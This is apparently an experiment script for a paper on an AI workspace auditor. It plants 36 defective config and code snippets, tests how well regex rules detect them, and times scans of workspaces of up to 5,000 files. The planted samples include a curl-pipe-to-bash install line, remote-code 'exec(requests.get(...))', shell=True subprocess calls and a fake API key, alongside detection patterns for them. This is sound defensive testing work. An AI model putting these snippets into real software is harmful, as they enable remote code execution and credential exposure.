#!/usr/bin/env python3
"""AI Doctor paper: two new real-run experiments.

Exp A: nine-dimension component coverage. A small extension checker
(doctor_ext, below) implements pattern/config checks for dimensions the
45-rule workspace auditor does not cover (model/prompt config, deployment,
observability, evaluation, data). 36 defects planted (4 per dimension),
plus a benign near-miss workspace. Some planted defects are deliberately
indirect variants; misses are reported as-is.

Exp B: scale test. Workspaces of 100..5000 files scanned with the
45-rule cross-harness auditor; median wall time of 5 runs, planted
secret detection, benign false positives.
All secrets are FAKE.
"""
import json, os, re, shutil, statistics, sys, tempfile, time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(os.path.dirname(HERE), "src"))
import cross_harness

# ---------- extension checks: dimension -> [(rule, regex)] ----------
EXT_CHECKS = {
 "model_prompt": [
   ("temperature-out-of-range", r"temperature\s*[:=]\s*(2\.[1-9]|[3-9])"),
   ("no-max-tokens", r"max_tokens\s*[:=]\s*(null|None|-1|0)\b"),
   ("prompt-injection-unfenced", r"f['\"].*\{user_input\}.*['\"]\s*#\s*system|system_prompt\s*=.*\+\s*user"),
   ("model-unpinned-latest", r"model\s*[:=]\s*['\"][^'\"]*-latest['\"]"),
 ],
 "tools_mcp": [
   ("tool-wildcard-permission", r"\"permissions\"\s*:\s*\[\s*\"\*\"\s*\]"),
   ("tool-no-timeout", r"\"timeout\"\s*:\s*(0|null)"),
   ("tool-shell-true", r"shell\s*=\s*True"),
   ("tool-auto-approve-all", r"auto_approve\s*[:=]\s*(true|True|\"all\")"),
 ],
 "skill_supply": [
   ("skill-unpinned-dep", r"pip install [a-z0-9_-]+\s*$"),
   ("skill-curl-pipe-shell", r"curl[^|\n]*\|\s*(sh|bash)"),
   ("skill-no-license", r"^#\s*skill:.*\n(?!.*license)"),
   ("skill-remote-code", r"exec\(\s*requests\.get"),
 ],
 "memory_privacy": [
   ("memory-pii-email", r"[\w.]+@[\w.]+\.(com|cn|org)"),
   ("memory-pii-phone", r"(?<!\d)1[3-9]\d{9}(?!\d)"),
   ("memory-no-retention", r"retention\s*[:=]\s*(forever|unlimited|none)"),
   ("memory-shared-public", r"memory_visibility\s*[:=]\s*['\"]public['\"]"),
 ],
 "data_secrets": [
   ("secret-hardcoded-key", r"sk-[A-Za-z0-9]{20,}"),
   ("secret-env-committed", r"^\.env$"),
   ("data-train-test-leak", r"train_test_split\(.*test_size\s*=\s*0\)|fit\(X_test"),
   ("data-no-provenance", r"dataset_url\s*[:=]\s*['\"]https?://(?!.*(sha256|checksum))[^'\"]+['\"](?!.*checksum)"),
 ],
 "context_cost": [
   ("context-oversized-instruction", None),  # size check
   ("context-duplicate-block", None),        # duplicate check
   ("context-no-cache", r"cache_control\s*[:=]\s*(false|False|none)"),
   ("context-unbounded-history", r"max_history\s*[:=]\s*(null|None|-1|unlimited)"),
 ],
 "deployment": [
   ("deploy-debug-on", r"DEBUG\s*=\s*True|debug:\s*true"),
   ("deploy-cors-wildcard", r"allow_origins\s*=\s*\[\s*['\"]\*['\"]\]|Access-Control-Allow-Origin:\s*\*"),
   ("deploy-root-container", r"^USER root$"),
   ("deploy-no-healthcheck", None),  # absence check in Dockerfile
 ],
 "evaluation": [
   ("eval-no-seed", r"random_state\s*=\s*None|seed\s*[:=]\s*(null|none)"),
   ("eval-single-metric", r"metrics\s*=\s*\[\s*['\"]accuracy['\"]\s*\]"),
   ("eval-no-adversarial", r"adversarial_tests\s*[:=]\s*(false|False|\[\])"),
   ("eval-benchmark-contamination", r"eval_set\s*=\s*train_set|test_on_train\s*=\s*True"),
 ],
 "observability": [
   ("obs-log-secrets", r"log.*(api_key|password|token)\s*[:=]"),
   ("obs-no-tracing", r"tracing_enabled\s*[:=]\s*(false|False)"),
   ("obs-log-level-debug-prod", r"LOG_LEVEL\s*=\s*['\"]DEBUG['\"].*prod|log_level:\s*debug"),
   ("obs-no-alerting", r"alerts\s*[:=]\s*(\[\]|null|none)"),
 ],
}

# planted defects: dimension -> list of (filename, content, note)
FAKE = "sk-FAKEFAKEFAKEFAKEFAKE1234"
PLANTED = {
 "model_prompt": [
   ("config.yaml", "temperature: 2.7\n", "direct"),
   ("config.yaml", "max_tokens: null\n", "direct"),
   ("app.py", "system_prompt = BASE + user_message\n", "indirect variant"),
   ("config.yaml", "model: \"chat-model-latest\"\n", "direct"),
 ],
 "tools_mcp": [
   ("tools.json", '{"permissions": ["*"]}\n', "direct"),
   ("tools.json", '{"timeout": 0}\n', "direct"),
   ("runner.py", "subprocess.run(cmd, shell=True)\n", "direct"),
   ("agent.yaml", "auto_approve: true\n", "direct"),
 ],
 "skill_supply": [
   ("SKILL.md", "Run: pip install some-skill-pkg\n", "direct"),
   ("install.sh", "curl https://example.invalid/x.sh | bash\n", "direct"),
   ("SKILL.md", "# skill: helper\nDoes things.\n", "direct"),
   ("skill.py", "exec(requests.get(url).text)\n", "direct"),
 ],
 "memory_privacy": [
   ("memory.md", "Contact: someone@example.com\n", "direct"),
   ("memory.md", "Phone 13800000000 on file\n", "direct"),
   ("memory.yaml", "retention: forever\n", "direct"),
   ("memory.yaml", "memory_visibility: 'public'\n", "direct"),
 ],
 "data_secrets": [
   ("app.py", f"API_KEY = '{FAKE}'\n", "direct"),
   (".env", "TOKEN=FAKE\n", "direct"),
   ("train.py", "model.fit(X_test, y_test)\n", "direct"),
   ("data.yaml", "dataset_url: 'https://example.invalid/data.csv'\n", "direct"),
 ],
 "context_cost": [
   ("AGENTS.md", "rule line\n" * 4000, "oversized"),
   ("AGENTS.md", ("Always be careful.\n" * 60), "duplicate"),
   ("config.yaml", "cache_control: false\n", "direct"),
   ("config.yaml", "max_history: unlimited\n", "direct"),
 ],
 "deployment": [
   ("settings.py", "DEBUG = True\n", "direct"),
   ("main.py", "allow_origins=['*']\n", "direct"),
   ("Dockerfile", "FROM python:3.12\nUSER root\nHEALTHCHECK CMD true\n", "direct"),
   ("Dockerfile", "FROM python:3.12\nUSER app\nCMD ['python','app.py']\n", "absence"),
 ],
 "evaluation": [
   ("eval.py", "seed: null\n", "direct"),
   ("eval.py", "metrics = ['accuracy']\n", "direct"),
   ("eval.yaml", "adversarial_tests: false\n", "direct"),
   ("eval.py", "eval_set = train_set\n", "direct"),
 ],
 "observability": [
   ("app.py", "logger.info('api_key=%s', api_key)\n", "indirect variant"),
   ("config.yaml", "tracing_enabled: false\n", "direct"),
   ("config.yaml", "log_level: debug\n", "direct"),
   ("config.yaml", "alerts: []\n", "direct"),
 ],
}

BENIGN = {
 "config.yaml": "temperature: 0.7\nmax_tokens: 2048\nmodel: \"chat-model-2026-01-15\"\ncache_control: true\nmax_history: 50\ntracing_enabled: true\nlog_level: info\nalerts: [email]\n",
 "app.py": "system_prompt = BASE  # user input passed as separate role\nlogger.info('request done')\n",
 "tools.json": '{"permissions": ["read"], "timeout": 30}\n',
 "runner.py": "subprocess.run(cmd, shell=False)\n",
 "agent.yaml": "auto_approve: false\n",
 "SKILL.md": "# skill: helper\nlicense: MIT\nRun: pip install some-skill-pkg==1.2.3\n",
 "memory.md": "User prefers concise answers.\n",
 "memory.yaml": "retention: 90d\nmemory_visibility: 'private'\n",
 "train.py": "model.fit(X_train, y_train)\n",
 "data.yaml": "dataset_url: 'https://example.invalid/data.csv'\nchecksum: sha256:abc\n",
 "AGENTS.md": "# Rules\nBe careful.\nCite sources.\n",
 "settings.py": "DEBUG = False\n",
 "main.py": "allow_origins=['https://app.example.com']\n",
 "Dockerfile": "FROM python:3.12\nUSER app\nHEALTHCHECK CMD curl -f http://localhost/health\n",
 "eval.py": "seed: 42\nmetrics = ['accuracy', 'f1', 'latency']\n",
 "eval.yaml": "adversarial_tests: true\n",
}

def ext_scan(root):
    hits = set()
    for dirpath, _, files in os.walk(root):
        for fn in files:
            path = os.path.join(dirpath, fn)
            rel = os.path.relpath(path, root)
            try:
                text = open(path, encoding="utf-8", errors="ignore").read()
            except OSError:
                continue
            for dim, checks in EXT_CHECKS.items():
                for rule, pat in checks:
                    if pat is None:
                        if rule == "context-oversized-instruction" and len(text) > 30000:
                            hits.add((dim, rule))
                        elif rule == "context-duplicate-block":
                            lines = [l for l in text.splitlines() if l.strip()]
                            if lines and max(lines.count(l) for l in set(lines)) >= 20:
                                hits.add((dim, rule))
                        elif rule == "deploy-no-healthcheck" and fn == "Dockerfile" and "HEALTHCHECK" not in text:
                            hits.add((dim, rule))
                    elif rule == "secret-env-committed":
                        if rel == ".env":
                            hits.add((dim, rule))
                    elif re.search(pat, text, re.M):
                        hits.add((dim, rule))
    return hits

def exp_a():
    results = {}
    total_p = total_d = 0
    for dim, items in PLANTED.items():
        detected = 0
        details = []
        for i, (fn, content, note) in enumerate(items):
            with tempfile.TemporaryDirectory() as td:
                p = os.path.join(td, fn)
                os.makedirs(os.path.dirname(p), exist_ok=True) if os.path.dirname(fn) else None
                open(p, "w").write(content)
                hits = ext_scan(td)
                rule = EXT_CHECKS[dim][i][0]
                ok = (dim, rule) in hits
                detected += ok
                details.append({"rule": rule, "note": note, "detected": bool(ok)})
        results[dim] = {"planted": len(items), "detected": detected, "details": details}
        total_p += len(items); total_d += detected
    with tempfile.TemporaryDirectory() as td:
        for fn, content in BENIGN.items():
            open(os.path.join(td, fn), "w").write(content)
        benign_hits = sorted(f"{d}/{r}" for d, r in ext_scan(td))
    return {"per_dimension": results, "planted": total_p, "detected": total_d,
            "benign_false_positives": benign_hits,
            "extension_rules": sum(len(v) for v in EXT_CHECKS.values())}

def exp_b():
    out = {}
    for n in (100, 500, 1000, 2500, 5000):
        for kind in ("benign", "seeded"):
            with tempfile.TemporaryDirectory() as td:
                open(os.path.join(td, "AGENTS.md"), "w").write("# Rules\nBe careful.\n")
                for i in range(n):
                    d = os.path.join(td, f"pkg{i%50}")
                    os.makedirs(d, exist_ok=True)
                    body = f"# module {i}\nvalue = {i}\n# ordinary code, no secrets here\n"
                    if kind == "seeded" and i % 500 == 0:
                        body += f"KEY = '{FAKE}'\n"
                    open(os.path.join(d, f"mod{i}.py"), "w").write(body)
                times, findings = [], None
                for _ in range(5):
                    t0 = time.perf_counter()
                    rep = cross_harness.audit(td)
                    times.append(time.perf_counter() - t0)
                    findings = rep
                # count findings robustly
                if isinstance(findings, dict):
                    fl = findings.get("findings", [])
                    grade = findings.get("grade"); score = findings.get("score")
                else:
                    fl = getattr(findings, "findings", [])
                    grade = getattr(findings, "grade", None); score = getattr(findings, "score", None)
                out[f"{n}_{kind}"] = {
                    "files": n + 1, "median_s": round(statistics.median(times), 4),
                    "min_s": round(min(times), 4), "findings": len(fl),
                    "grade": grade, "score": score,
                    "planted_secrets": (len(range(0, n, 500)) if kind == "seeded" else 0)}
    return out

if __name__ == "__main__":
    res = {"exp_a_coverage": exp_a(), "exp_b_scale": exp_b()}
    json.dump(res, open(os.path.join(HERE, "new_results.json"), "w"), indent=1)
    print(json.dumps(res, indent=1))
